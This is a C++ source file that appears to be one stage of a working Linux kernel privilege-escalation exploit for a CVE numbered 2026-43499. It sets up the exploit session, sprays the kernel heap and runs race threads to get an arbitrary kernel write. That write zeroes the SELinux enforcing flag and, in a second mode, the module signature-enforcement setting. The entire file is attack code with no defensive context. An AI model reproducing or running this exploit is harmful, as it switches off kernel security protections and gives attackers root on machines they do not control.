#include "session/backend/cve_2026_43499_backend.hpp"

#include "attack/ops.hpp"
#include "common.h"
#include "kernel/target.h"
#include "race/threads.hpp"
#include "route/route_api.hpp"
#include "support/decls.hpp"
#include "support/fatal_error.hpp"

#include <cstring>
#include <unistd.h>

namespace lsprivilege::session::backend {
    namespace {
        bool verify_selinux_permissive() {
            if (!attack::check_selinux_off()) return false;
            pr_success("SELinux permissive\n");
            return true;
        }

        StageResult w1_only(ExploitSession &session) {
            if (attack::check_selinux_off()) {
                pr_success("SELinux already permissive\n");
                return StageResult::Done;
            }
            if (!attack::enforce_readable()) {
                pr_warning("SELinux enforce unreadable; assuming enforcing and running W1\n");
            }
            attack::timer_mark("pre-W1 drain");
            const uintptr_t target =
                    session.addresses.data_alias(lsprivilege::profile::selinux_enforcing());
            if (!attack::in_direct_map(target)) {
                pr_warning("W1: SELinux: target 0x%016zx is outside the kernel address bound, not attempting\n",
                           target);
                pr_warning("Write 1 failed\n");
                return StageResult::Failed;
            }
            attack::slab_drain();
            pr_info("W1: SELinux attempt 1/1\n");
            const memory::WriteRequest request =
                    memory::WriteRequest::make(target, memory::WriteMode::Zero, false);
            const Status routed = Cve2026_43499Policy::attack_write(
                    session, request, "W1: SELinux");
            if (!routed) {
                pr_warning("W1: SELinux attempt 1 route failed; backing off\n");
                usleep(100000);
            } else {
                const uint32_t settle_us = session.profile.w1_settle_us();
                if (settle_us) usleep(settle_us);
                if (verify_selinux_permissive()) {
                    pr_success("W1 done (w1-only); exiting\n");
                    support::log_sync();
                    return StageResult::Done;
                }
                usleep(50000);
            }
            if (verify_selinux_permissive()) {
                pr_success("W1 done (w1-only); exiting\n");
                support::log_sync();
                return StageResult::Done;
            }
            pr_warning("Write 1 failed\n");
            return StageResult::Failed;
        }

        bool sig_enforce_is_clear(bool *readable) {
            char buf[32] = {};
            support::read_first_line("/sys/module/module/parameters/sig_enforce",
                                     buf, sizeof(buf));
            if (readable) *readable = std::strcmp(buf, "unreadable") != 0;
            pr_info("sig_enforce=%s\n", buf);
            return buf[0] == 'N' || buf[0] == '0';
        }

        StageResult zero_only(ExploitSession &session, uint64_t image_addr) {
            if (!attack::check_selinux_off()) {
                pr_warning("SELinux not Permissive; refusing zero-only write\n");
                return StageResult::Failed;
            }
            const uintptr_t target =
                    session.addresses.data_alias(static_cast<uintptr_t>(image_addr));
            pr_info("W1c: target image=0x%016llx alias=0x%016zx\n",
                    static_cast<unsigned long long>(image_addr), target);
            if (!attack::in_direct_map(target)) {
                pr_warning("W1c: target is outside the kernel address bound, not attempting\n");
                return StageResult::Failed;
            }
            const memory::WriteRequest request =
                    memory::WriteRequest::make(target, memory::WriteMode::Zero, true);
            const Status ok = Cve2026_43499Policy::attack_write(
                    session, request, "W1c: extra zero write");
            if (!ok) {
                pr_warning("W1c: extra zero write did not verify\n");
                return StageResult::Failed;
            }
            bool readable = false;
            const bool cleared = sig_enforce_is_clear(&readable);
            if (readable && !cleared) {
                pr_warning("sig_enforce still enforcing after zero-only write\n");
                return StageResult::Failed;
            }
            pr_success("zero-only done\n");
            support::log_sync();
            return StageResult::Done;
        }
    } // namespace

    StageResult Cve2026_43499Policy::run_setup(ExploitSession &session,
                                               const profile::kernel_offsets &decoded) {
        session.heap.init();
        support::disable_rseq_for_thread();
        kernel::set_unbuffer();
        signal(SIGPIPE, SIG_IGN);
        kernel::set_limit();
        if (config::runtime_config_snapshot().init() != 0) {
            pr_error("runtime configuration failed errno=%d\n", errno);
            return StageResult::Failed;
        }
        if (!session.profile.loaded()) {
            attack::install_profile(decoded);
        }
        pr_info("iomem cache: skipped (image-alias build)\n");
        support::log_startup_context();
        support::init_p0_profile();
        kernel::pin_to_core(static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
        pr_info("main thread running on cpu=%d\n", sched_getcpu());
        attack::timer_reset();
        attack::timer_mark("exploit start");
        return StageResult::Continue;
    }

    Status Cve2026_43499Policy::attack_write(ExploitSession &session,
                                              const memory::WriteRequest &request,
                                              const char *desc) {
        pr_info("=== %s === target=0x%016zx mode=%d leaf=%d\n", desc,
                request.target, static_cast<int32_t>(request.mode),
                !request.preserve_child);
        if (!attack::in_direct_map(request.target)) {
            pr_warning("  target is outside the kernel address bound, not writing\n");
            return 0;
        }
        attack::timer_mark("  heap spray start");
        session.heap.current.base = support::prepare_good_kernel_page(request);
        if (!session.heap.current.base) {
            pr_warning("  heap spray failed\n");
            return 0;
        }
        attack::timer_mark("  heap spray done");
        const Status routed = race::run_main_route_threads(request);
        attack::timer_mark("  PI route done");
        if (!routed) {
            pr_warning("  PI route did not produce a verified write\n");
        }
        return routed;
    }

    StageResult Cve2026_43499Policy::run_recover(ExploitSession &session,
                                                 const profile::kernel_offsets &decoded) {
        if (run_setup(session, decoded) != StageResult::Continue) {
            return StageResult::Failed;
        }
        const config::RuntimeConfig &runtime = config::runtime_config_snapshot();
        if (runtime.run_mode == config::RunMode::W1Only) {
            return w1_only(session);
        }
        if (runtime.run_mode == config::RunMode::ZeroOnly) {
            return zero_only(session, runtime.zero_write.image_addr);
        }
        pr_warning("no mode selected (use --w1-only or --zero-only)\n");
        return StageResult::Failed;
    }
} // namespace lsprivilege::session::backend
